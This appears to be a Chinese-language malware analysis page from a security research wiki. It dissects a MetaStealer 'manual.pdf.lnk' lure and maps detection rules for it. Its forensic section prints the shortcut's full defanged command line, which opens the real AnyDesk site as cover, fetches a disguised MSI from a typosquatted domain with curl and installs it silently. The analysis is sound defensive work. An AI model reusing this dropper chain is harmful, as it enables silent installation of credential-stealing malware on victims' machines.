---
type: sample-analysis
title: "Windows 2025-10 MetaStealer 说明文档诱饵 manual.pdf.lnk（打开真 anydesk[.]com 掩护 + 仿冒域 anydesck[.]net 下载伪 PDF 改名静默装 MSI 实样）"
track: "密码框诱导"
platform: "Windows"
family: "MetaStealer-AnyDesck-LNK"
sha256: "bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6"
sample_date: "2025-10-28"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/bf90501b49ed366e/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip"
parent_page: "[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链.md"
attack_surface: ["Windows-LNK-Cmd-Dropper", "Windows-Credential-Stealer"]
coercion_mechanisms: ["software-manual-pdf-double-extension-lure", "legitimate-anydesk-website-visual-distraction"]
evasion_techniques: ["typosquatted-anydesck-net-domain", "pdf-disguised-msi-rename-su35sp-ms", "same-builder-desktop-gm3ka0f-campaign"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2025-10 MetaStealer 说明文档诱饵 manual.pdf.lnk（打开真 anydesk[.]com 掩护 + 仿冒域 anydesck[.]net 下载伪 PDF 改名静默装 MSI 实样）

> 归属主线：`密码框诱导` | 平台：`Windows` | 家族：`MetaStealer-AnyDesck-LNK` | 关联事件页：[[[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6` |
| **归档 SHA-256（MalwareBazaar）** | `bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6` |
| **原始样本名 / 格式 / 体积** | `manual.pdf.lnk` / `lnk` / `3,015` bytes |
| **捕获时间 / 家族标签** | `2025-10-28` / `MetaStealer` |
| **本地解压样本路径（永久留存）** | [bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/bf90501b49ed366e/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk) |
| **本地原始加密归档（永久留存）** | [bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-10-28 捕获的 **`MetaStealer` 凭据窃密器工业化投递集群（同一构建机 `desktop-gm3ka0f`，与第 47 波 UPS/AnyDesk 样本同源）** 新变种 **`manual.pdf.lnk`**（3,015 字节）。双击后该快捷方式同步实施“明暗双线”欺骗：明面执行 `start msedge "hxxps://anydesk[.]com"` 打开真正的 AnyDesk 官网转移受害者注意力；暗中调用 `curl -sLo "%TEMP%\manual.pdf" "hxxps://anydesck[.]net/download/fhst[.]pdf"` 从一字母拼写仿冒域 **`anydesck[.]net`** 下载实为 MSI 的伪 PDF，重命名为无标准后缀的 **`su35sp.ms`**，再以 **`msiexec /i "%TEMP%\su35sp.ms" /qn`** 全静默无弹窗安装 `MetaStealer` 收割浏览器与加密钱包凭据！

### 实测字节级取证证据
- 明暗双线 + 仿冒域 + 改名静默 MSI 铁证：`cmd[.]exe /c start msedge 'hxxps://anydesk[.]com' && curl -sLo '%TEMP%\manual[.]pdf' 'hxxps://anydesck[.]net/download/fhst[.]pdf' && ren '%TEMP%\manual[.]pdf' 'su35sp[.]ms' && msiexec /i '%TEMP%\su35sp[.]ms' /qn`（构建机 `desktop-gm3ka0f`）。

## 3. 端到端诱骗与执行链条

发送假操作手册 `manual.pdf.lnk` -> 双击弹出真 `anydesk.com` 网页麻痹受害者 -> 后台 `curl` 从仿冒域 `anydesck[.]net` 下载伪 PDF 并改名为 `.ms` 静默调用 `msiexec /qn` -> 植入 `MetaStealer` 窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.lnk` 命令行同时含 `curl` 下载伪 `.pdf` + `ren` + `msiexec /i ... /qn` 100% 静态判黑；`HSDR` 阻断 `cmd.exe` 将 `%TEMP%\*.pdf` 重命名后交由 `msiexec.exe /qn` 静默安装。
